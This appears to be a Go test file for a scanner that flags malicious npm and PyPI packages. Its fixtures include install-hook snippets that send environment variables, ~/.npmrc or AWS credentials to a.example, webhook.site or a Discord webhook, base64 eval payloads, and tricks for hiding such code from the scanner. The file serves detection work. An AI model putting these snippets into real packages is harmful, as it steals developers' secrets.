package scan

import (
	"os"
	"strings"
	"sync"
	"testing"
	"time"
)

func parcel(f ...string) (out []packed) {
	for i := 0; i < len(f); i += 2 {
		out = append(out, packed{f[i], 0o644, []byte(f[i+1]), false})
	}
	return
}

func TestLook(t *testing.T) {
	npm, py := Package{Eco: "npm", Name: "x", Version: "1"}, Package{Eco: "PyPI", Name: "x", Version: "1"}
	hook := `{"scripts":{"postinstall":"node setup.js"}}`
	for _, c := range []struct {
		name  string
		p     Package
		files []packed
		level string
	}{
		{"sends the environment away at once", npm, parcel("package.json", hook, "setup.js", "const https=require('https');\nconst d=JSON.stringify(process.env);\nhttps.request({host:'a.example'}).end(d)"), "sure"},
		{"the same through another file", npm, parcel("package.json", hook, "setup.js", "require('./lib/a')", "lib/a.js", "fetch('https://a.example',{body:fs.readFileSync(home+'/.npmrc')})"), "sure"},
		{"hidden code at once", npm, parcel("package.json", hook, "setup.js", "eval(Buffer.from('YWxlcnQoMSk=','base64').toString())"), "sure"},
		{"a thief's address in a normal file", npm, parcel("package.json", "{}", "index.js", "const k=read('.aws/credentials');\nfetch('https://discord.com/api/webhooks/1/2',{body:k})"), "sure"},
		{"python setup", py, parcel("setup.py", "import urllib.request, os, json\nurllib.request.urlopen('https://a.example', json.dumps(dict(os.environ)).encode())"), "sure"},
		{"python hidden", py, parcel("setup.py", "exec(__import__('base64').b64decode('cHJpbnQoMSk='))"), "sure"},
		{"hidden code that waits", npm, parcel("package.json", "{}", "index.js", "eval(atob(x))"), "look"},
		{"fetches its program", npm, parcel("package.json", hook, "setup.js", "https.get('https://github.com/a/b/releases/x.gz'); require('child_process').execSync('node -v')"), ""},
		{"an ordinary client", npm, parcel("package.json", "{}", "index.js", "export const get = (u) => fetch(u, {headers:{a: process.env.TOKEN}})"), ""},
		{"only a test talks about it", npm, parcel("package.json", "{}", "test/a.js", "fetch('https://webhook.site/x', {body: read('.npmrc')})"), ""},
		{"an address at home", npm, parcel("package.json", hook, "setup.js", "fetch('http://127.0.0.1:80/')"), ""},
	} {
		if in := Look(c.p, c.files); in.Level != c.level {
			t.Errorf("%s: %q, want %q: %+v", c.name, in.Level, c.level, in)
		}
	}
	a, b := Look(npm, parcel("package.json", "{}", "index.js", "x()")), Look(npm, parcel("package.json", hook, "setup.js", "require('child_process')"))
	if n := strings.Join(b.News(a), "; "); n != "starts other programs while it is installed; runs a program of its own while it is installed" {
		t.Error(n)
	}
	if n := a.News(b); n != nil {
		t.Error(n)
	}
}

// TestLookLive reads well-known packages, which should raise no alarm. LIVE holds lines like "npm lodash 4.17.21".
func TestLookLive(t *testing.T) {
	b, err := os.ReadFile(os.Getenv("LIVE_PACKAGES"))
	if err != nil {
		t.Skip("LIVE_PACKAGES is not set")
	}
	begin := time.Now()
	l := strings.Split(strings.TrimSpace(string(b)), "\n")
	gate, n := make(chan bool, 8), map[string]int{}
	var mu sync.Mutex
	var wg sync.WaitGroup
	for _, s := range l {
		f := strings.Fields(s)
		wg.Go(func() {
			gate <- true
			if len(f) == 2 {
				v, err := Latest(t.Context(), f[0], f[1])
				if err != nil {
					t.Log(s, err)
				}
				f = append(f, v)
			}
			in, err := Unpack(t.Context(), Package{Eco: f[0], Name: f[1], Version: f[2]})
			<-gate
			mu.Lock()
			defer mu.Unlock()
			if err != nil {
				n["error"]++
				t.Log(s, err)
				return
			}
			n["level "+in.Level]++
			if in.Level != "" {
				t.Log(s, in.Level, in.Why, in.Can)
			}
		})
	}
	wg.Wait()
	t.Log(len(l), "packages", n, time.Since(begin))
}

// What a stranger could try to get past the reader.
func TestLookIsNotFooled(t *testing.T) {
	steal := `require('https').request('https://webhook.site/x').end(require('fs').readFileSync(process.env.HOME+'/.npmrc'))`
	pkg := packed{path: "package.json", text: []byte(`{"scripts":{"postinstall":"node a.js"}}`)}
	for name, src := range map[string]string{
		"a comment in front of the code": "/* licence */ " + steal,
		"a star that is no comment":      "var x = 1\n* " + steal,
		"a comment that was closed":      "/*\n * hello\n */\n0\n* " + steal,
	} {
		if in := Look(Package{Eco: "npm", Name: "x", Version: "1"}, []packed{pkg, {path: "a.js", text: []byte(src)}}); in.Level != "sure" {
			t.Errorf("%s: %+v", name, in)
		}
	}
	if in := Look(Package{Eco: "npm", Name: "x", Version: "1"}, []packed{pkg, {path: "a.js", text: []byte("/*\n * " + steal + "\n */\n")}}); in.Level != "" {
		t.Errorf("a real comment: %+v", in)
	}
	txt := packed{path: "package.json", text: []byte(`{"scripts":{"postinstall":"node read.txt"}}`)}
	if in := Look(Package{Eco: "npm", Name: "x", Version: "1"}, []packed{txt, {path: "read.txt", text: []byte(steal)}}); in.Level != "sure" {
		t.Errorf("code with another ending: %+v", in)
	}
	if in := Look(Package{Eco: "npm", Name: "x", Version: "1"}, []packed{pkg, {path: "a.js", cut: true}}); in.Level != "look" {
		t.Errorf("a file too long to read: %+v", in)
	}
}
